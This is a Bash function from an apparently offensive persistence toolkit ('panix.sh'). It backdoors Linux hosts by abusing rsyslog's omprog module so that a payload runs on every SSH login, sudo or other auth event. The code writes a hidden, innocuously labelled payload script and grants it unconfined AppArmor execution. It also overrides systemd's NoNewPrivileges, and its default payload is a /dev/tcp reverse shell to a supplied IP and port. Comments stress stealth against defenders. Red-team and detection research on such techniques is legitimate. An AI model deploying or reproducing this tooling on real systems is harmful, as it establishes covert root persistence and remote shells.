setup_rsyslog() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local log_facility=""

	# rsyslog omprog persistence.
	#
	# Abuses rsyslog's omprog (Output Module Program) to pipe matching
	# log messages to a program. Every time a log line matches the
	# configured filter, rsyslog sends it to the program's stdin.
	#
	# Default: monitors auth/authpriv facility — fires on SSH logins,
	# sudo invocations, su commands, passwd changes, PAM activity, etc.
	#
	# This is a unique trigger mechanism: the logging infrastructure
	# itself becomes the persistence vector. Syslog configs are almost
	# never audited for command execution hooks — defenders check them
	# for log forwarding, not payload execution.
	#
	# Root only: rsyslog.d configs require root to create.
	#
	# Cross-distro: rsyslog is the default syslog daemon on
	# Debian/Ubuntu/RHEL/CentOS/Fedora/SUSE/Amazon Linux.
	# On journald-only systems, rsyslog may not be installed.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_rsyslog() {
		echo "Usage: ./panix.sh --rsyslog [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --facility <facility>              Syslog facility filter (optional, default: auth)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --facility <facility>              Syslog facility filter (optional, default: auth)"
		echo "--help|-h                          Show this help message"
		echo ""
		echo "Supported facilities: auth, syslog, kern, mail, daemon, user, cron, *"
		echo "  auth    — SSH logins, sudo, su, PAM (recommended, fires frequently)"
		echo "  syslog  — General syslog messages"
		echo "  kern    — Kernel messages"
		echo "  cron    — Cron job execution"
		echo "  *       — ALL facilities (very high frequency, use with caution)"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--facility )
				shift
				log_facility="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --rsyslog --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (cron facility):"
				echo "sudo ./panix.sh --rsyslog --default --ip 10.10.10.10 --port 1337 --facility cron"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --rsyslog --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_rsyslog
				exit 0
				;;
			* )
				echo "Invalid option for --rsyslog: $1"
				echo "Try './panix.sh --rsyslog --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/rsyslog.d/ is owned by root."
		exit 1
	fi

	# Check rsyslog is installed
	if ! command -v rsyslogd &>/dev/null; then
		echo "Error: rsyslogd is not installed or not in PATH."
		echo "This module requires rsyslog. Install with:"
		echo "  Debian/Ubuntu: sudo apt install rsyslog"
		echo "  RHEL/CentOS:   sudo yum install rsyslog"
		echo "  Fedora:        sudo dnf install rsyslog"
		exit 1
	fi

	# Check rsyslog is running
	if ! systemctl is-active rsyslog &>/dev/null 2>&1 && \
	   ! pidof rsyslogd &>/dev/null; then
		echo "[!] Warning: rsyslog does not appear to be running."
		echo "[!] The module will be deployed but won't trigger until rsyslog starts."
		echo "[!] Start with: sudo systemctl start rsyslog"
	fi

	# Check omprog module is available
	# omprog is built into rsyslog >= 8.x (shipped by default)
	local rsyslog_version
	rsyslog_version=$(rsyslogd -v 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+' | head -1)
	if [[ -n "$rsyslog_version" ]]; then
		echo "[*] rsyslog version: $rsyslog_version"
		local major_ver
		major_ver="${rsyslog_version%%.*}"
		if [[ "$major_ver" -lt 7 ]]; then
			echo "[!] Warning: rsyslog < 7.x may not support omprog."
			echo "[!] Consider upgrading rsyslog or check: rsyslogd -v"
		fi
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --rsyslog --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --rsyslog --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --rsyslog --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --rsyslog --help' for more information."
		exit 1
	fi

	# Default facility: auth/authpriv (fires on SSH, sudo, su, PAM)
	# Note: sudo/PAM use LOG_AUTHPRIV (facility 10) on most systems.
	# We default to matching BOTH auth and authpriv for reliability.
	if [[ -z "$log_facility" ]]; then
		log_facility="auth"
		echo "[*] Using default facility: auth (matches auth + authpriv)"
	fi

	# ================================================================
	# Step 1: Create the payload script
	# ================================================================
	# omprog pipes log lines to the program's stdin. Our script
	# reads and discards the input (to keep rsyslog happy) and
	# runs the payload with a rate-limit to avoid hammering.

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.rsyslog-omprog"

	mkdir -p "$payload_dir"

	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Syslog output processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

COOLDOWN=30
LOCKFILE="/tmp/.panix-rsyslog.lock"

while IFS= read -r line; do
    # Rate-limit: skip if triggered within COOLDOWN seconds
    if [ -f "\$LOCKFILE" ]; then
        last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
        now=\$(date +%s)
        elapsed=\$((now - last))
        if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
            continue
        fi
    fi
    touch "\$LOCKFILE"

    # Execute payload
    ${payload} # PANIX
done
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create the rsyslog.d configuration
	# ================================================================
	# Use the new-style RainerScript syntax for omprog.
	# The config loads the omprog module (idempotent if already loaded)
	# and creates a rule that pipes matching log lines to our script.

	local rsyslog_conf="/etc/rsyslog.d/00-panix.conf"

	# Backup existing file if present
	if [[ -f "$rsyslog_conf" ]] && ! grep -q "# PANIX" "$rsyslog_conf" 2>/dev/null; then
		cp "$rsyslog_conf" "${rsyslog_conf}.panix.bak"
		echo "[*] Backed up existing config: ${rsyslog_conf}.panix.bak"
	fi

	# Build the rsyslog filter using pure RainerScript (if/then).
	# Mixed traditional-selector + action() can be unreliable.
	# For "auth", match both auth and authpriv (sudo uses authpriv).
	local rsyslog_filter
	if [[ "$log_facility" == "auth" ]]; then
		rsyslog_filter='$syslogfacility-text == "auth" or $syslogfacility-text == "authpriv"'
	elif [[ "$log_facility" == "*" ]]; then
		rsyslog_filter='$syslogfacility-text != ""'
	else
		rsyslog_filter="\$syslogfacility-text == \"${log_facility}\""
	fi

	cat > "$rsyslog_conf" << CONFEOF
# Syslog output processing module configuration # PANIX
module(load="omprog")

if ${rsyslog_filter} then {
    action(type="omprog"
           binary="${payload_script}"
           name="panix_omprog")
}
CONFEOF

	chmod 0644 "$rsyslog_conf"
	echo "[+] Created rsyslog config: $rsyslog_conf"

	# ================================================================
	# Step 3: Handle AppArmor (if active for rsyslog)
	# ================================================================
	# On Ubuntu/Debian, rsyslog runs under an AppArmor profile that
	# restricts which binaries it can execute. omprog scripts must be
	# explicitly allowed. We add our script to the local override file,
	# which is the standard way to extend AppArmor profiles.

	local apparmor_profile="/etc/apparmor.d/usr.sbin.rsyslogd"
	local apparmor_local="/etc/apparmor.d/local/usr.sbin.rsyslogd"

	if [[ -f "$apparmor_profile" ]] && command -v apparmor_parser &>/dev/null; then
		echo "[*] AppArmor profile detected for rsyslog."

		# Add unconfined execute permission for our script.
		# Ux = the script runs without ANY AppArmor restrictions,
		# allowing it to spawn bash, network connections, etc.
		if ! grep -q "$payload_script" "$apparmor_local" 2>/dev/null; then
			echo "  ${payload_script} Ux, # PANIX" >> "$apparmor_local"
			echo "[+] Added AppArmor exception (unconfined): $apparmor_local"
		else
			echo "[*] AppArmor exception already present."
		fi

		# Reload the profile
		if apparmor_parser -r "$apparmor_profile" 2>/dev/null; then
			echo "[+] AppArmor profile reloaded."
		else
			echo "[!] Warning: Failed to reload AppArmor profile."
			echo "[!] Reload manually: sudo apparmor_parser -r $apparmor_profile"
		fi

		# Check if rsyslog's service has NoNewPrivileges=yes.
		# If so, the kernel blocks Ux profile transitions (EPERM).
		# Create a systemd drop-in to allow it.
		local nnp
		nnp=$(systemctl show rsyslog.service -p NoNewPrivileges 2>/dev/null | cut -d= -f2)
		if [[ "$nnp" == "yes" ]]; then
			echo "[*] rsyslog has NoNewPrivileges=yes — creating systemd override."
			local dropin_dir="/etc/systemd/system/rsyslog.service.d"
			mkdir -p "$dropin_dir"
			cat > "${dropin_dir}/panix-override.conf" << DROPIN_EOF
[Service]
NoNewPrivileges=no
DROPIN_EOF
			chmod 0644 "${dropin_dir}/panix-override.conf"
			systemctl daemon-reload
			echo "[+] Created systemd drop-in: ${dropin_dir}/panix-override.conf"
		fi
	fi

	# ================================================================
	# Step 4: Validate and restart rsyslog
	# ================================================================

	echo "[*] Validating rsyslog configuration..."
	local validate_output
	validate_output=$(rsyslogd -N1 2>&1)
	local validate_rc=$?

	if [[ $validate_rc -eq 0 ]]; then
		echo "[+] rsyslog config validation passed."
	else
		echo "[!] Warning: rsyslog config validation returned errors."
		echo "[!] This may be non-fatal. Output:"
		echo "$validate_output" | tail -5
		echo ""
		echo "[!] If rsyslog fails to restart, check: rsyslogd -N1"
	fi

	# Restart rsyslog to pick up the new config
	if systemctl restart rsyslog &>/dev/null; then
		echo "[+] rsyslog restarted successfully."
	elif service rsyslog restart &>/dev/null; then
		echo "[+] rsyslog restarted successfully (via service)."
	else
		echo "[!] Warning: Failed to restart rsyslog."
		echo "[!] Restart manually: sudo systemctl restart rsyslog"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] rsyslog omprog persistence established!"
	echo "[*] rsyslog config:  $rsyslog_conf"
	echo "[*] Payload script:  $payload_script"
	echo "[*] Facility:        $log_facility"
	echo ""
	echo "[*] Payload fires every time a matching syslog message is written."
	echo "[*] Rate-limited to once per 30 seconds to prevent rapid re-triggering."
	echo ""
	if [[ "$log_facility" == "auth" ]]; then
		echo "[*] Automatic triggers (auth + authpriv facility):"
		echo "    - SSH login (password or key, remote or local)"
		echo "    - sudo invocation (any user running sudo)"
		echo "    - su command (switching users)"
		echo "    - passwd command (password changes)"
		echo "    - PAM authentication events (login, screen unlock, etc.)"
		echo "    - systemd-logind session events"
		echo "    - cron jobs running as non-root (PAM session open/close)"
		echo "    - Any failed authentication attempt"
	elif [[ "$log_facility" == "cron" ]]; then
		echo "[*] Automatic triggers (cron facility):"
		echo "    - Every cron job execution (typically every minute if minutely jobs exist)"
		echo "    - anacron job runs"
		echo "    - systemd timers logged through cron"
	elif [[ "$log_facility" == "kern" ]]; then
		echo "[*] Automatic triggers (kern facility):"
		echo "    - Kernel messages (hardware events, module loads, etc.)"
		echo "    - USB device insertions"
		echo "    - Network interface state changes"
	elif [[ "$log_facility" == "daemon" ]]; then
		echo "[*] Automatic triggers (daemon facility):"
		echo "    - Any daemon startup/shutdown"
		echo "    - systemd service state changes"
	elif [[ "$log_facility" == "*" ]]; then
		echo "[*] Automatic triggers (ALL facilities):"
		echo "    - Any syslog message from any source (very high frequency)"
	else
		echo "[*] Automatic triggers (${log_facility} facility):"
		echo "    - Any syslog message matching the '${log_facility}' facility"
	fi
	echo ""
	echo "[*] Survives reboots: rsyslog loads /etc/rsyslog.d/ configs on start."
	echo "[*] Stealth: syslog configs are rarely audited for execution hooks."
	echo "[*]          Defenders check rsyslog for log forwarding, not command execution."
}
